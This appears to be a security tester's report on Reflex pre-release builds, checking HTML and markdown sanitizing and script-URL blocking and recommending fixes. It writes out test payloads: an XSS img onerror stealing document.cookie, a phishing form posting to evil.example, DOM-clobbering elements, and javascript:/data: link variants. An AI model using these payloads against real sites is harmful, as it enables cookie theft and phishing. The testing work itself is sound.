# Adversarial pass: #8185 (rx.html / rx.markdown sanitize), #8183 (script urls), #8180 (SharedState links)

2026-12-09, PyPI `reflex==0.12.0a4` (core 0.12.0a2, markdown 0.12.0a1, DOMPurify 3.5.1, react-markdown 10.1.0), dev mode,
Chromium. Control: `reflex==0.12.0a3` with core 0.12.0a1 / markdown 0.10.1a1. App: `probe_app.py`; drivers `drive*.js`.

**Call: nothing here blocks the final.** One real gap in the sanitize default (F1) and one upgrade trap (F2) are worth a
docs line each before the announcement; F2 also has a cheap code improvement.

## Findings

### F1. MEDIUM. Dynamic components skip the default sanitizing (bypass of #8185)
The default trusts any content that is not a Var. Inside a computed var that returns a component, state is a plain
Python `str`, so user input counts as "literal HTML written in the app".

```python
class S(rx.State):
    comment: str = '<img src=x onerror="alert(document.cookie)">'   # user input
    @rx.var
    def view(self) -> rx.Component:
        return rx.html(self.comment)        # not sanitized: onerror runs
def index(): return rx.el.div(S.view)
```
Observed on a4 (`/dyn1`): the `onerror` ran. With `sanitize=True` (`/dyn3`) it is stripped, so the workaround works.
Same reasoning applies to any component built at runtime from state values. Fix options: one sentence in
`docs/library/other/html_embed.md` and the upgrade guide ("in a computed var that returns a component, pass
`sanitize=True`"), or have `Html.create` / `Markdown.create` default to sanitizing when called outside page compilation.
Block final: no. The docs sentence should go in, since the breaking note reads as "state HTML is now safe".
(`rx.markdown` inside a dynamic component renders nothing at all on a3 and a4, a separate older bug, so only rx.html is reachable.)

### F2. MEDIUM (breakage). Sanitizing strips common safe HTML silently
State-held HTML that legitimate apps render loses content with no console message pointing at `sanitize`:
- `style` attributes and `<style>`: matplotlib SVG output (styles are inline), pandas `Styler.to_html()`, pygments
  `noclasses=True`, rich-text editor output, HTML email. Observed: `<p style='color:red'>` -> `<p>`, SVG `style='fill:red'` dropped.
- `<iframe>`: YouTube embeds, folium `_repr_html_()` -> removed entirely.
- `<script>`: removed (but scripts set through innerHTML never ran anyway, so plotly `fig.to_html()` did not work before either).
- `target` on links: `<a target="_blank">` -> opens in the same tab, leaving the app.
- In markdown: `class`, `style`, `<video>`, `<iframe>`, `<u>`, `<mark>`, `<font>`, `<center>` dropped (text kept).
Opt-out is all or nothing (`sanitize=False`), per call site, no app-wide switch, and no way to allow e.g. `style` only.
Suggest: (a) in dev, `console.warn` once when `DOMPurify.removed.length > 0`, naming `sanitize=False`; (b) list the cases
above in the upgrade guide. Block final: no.

### F3. LOW. What sanitized rx.html still lets through
DOMPurify defaults keep: `<form action="https://evil.example/..."><input type="password">` (phishing form inside
trusted UI), external `<img src>` (tracking), `class`, and unprefixed `id`/`name`. Observed: injected `<div id="root">`
made `document.getElementById("root")` return the attacker's node and `<form id="getBackendURL">` shadowed
`window.getBackendURL`. No script ran and Reflex's own code was unaffected. `class` is kept while `style` is
forbidden "so it can't overlay the page": in the blank app no existing class gave an overlay, but an app whose CSS has
`fixed inset-0` (Tailwind modals) would. rx.markdown is stricter (forms removed, ids prefixed). Hardening idea:
`FORBID_TAGS: ["style", "form"]`, `SANITIZE_NAMED_PROPS: true`. Block final: no.

### F4. LOW. `rx.cond` between two literals is treated as state HTML
`rx.html(rx.cond(S.flag, "<b style='color:red'>a</b>", "<i>b</i>"))` is sanitized (styles gone) and renders an empty
placeholder in the prerendered page. By design conservative; worth a docs mention. Block final: no.

## No weakness found
- **#8185 script execution**: 24 rx.html payloads and 25 rx.markdown payloads from state (img/svg/details handlers,
  script, iframe srcdoc, javascript:/data: links incl. entity and tab variants, SVG xlink, math/noscript/template
  mutation payloads, KaTeX `\href{javascript:}` via raw `<code class="math-inline">`, autolinks, images): none ran.
  f-strings, `+`, `rx.cond`, `rx.match`, `rx.foreach` items, dict items and raw JS Vars are all sanitized by default.
  Markdown tables, task lists, footnotes, code highlighting and math render the same as before.
- **#8183 redirect**: 35 url variants x backend handler / `is_external` / frontend `on_click`: every `javascript:`,
  `vbscript:`, `data:` form is blocked, including leading space, tab/newline inside the scheme, mixed case, control
  prefix. Non-ASCII-space, BOM, U+2028 and `%6a` variants are relative paths to the browser and go to a 404. See
  `out/redirect-matrix.txt`.
- **#8183 download**: frontend `rx.download(url=State.url)` blocks javascript:/vbscript:, downloads data:. Backend
  `rx.download(url=rx.get_upload_url(name))` with quotes, backslashes, U+2028, backticks, `</script>` in the name: parsed,
  never evaluated. (`../../ping` leaves `/_upload` but stays on the backend origin, as before.)
- **#8180**: code review only (prefix check in `authorize`, connect-time replacement in all three modes, ident encoding
  and long-token hashing, disk manager hashes the key). No gap found; not re-driven beyond the a4 gate run.

## Older issues seen along the way (a3 too, not from these PRs)
- `rx.markdown` inside `rx.foreach` logs React "change in the order of Hooks called by Foreach" when the list grows.
- `rx.markdown` returned from a computed var (dynamic component) renders nothing.
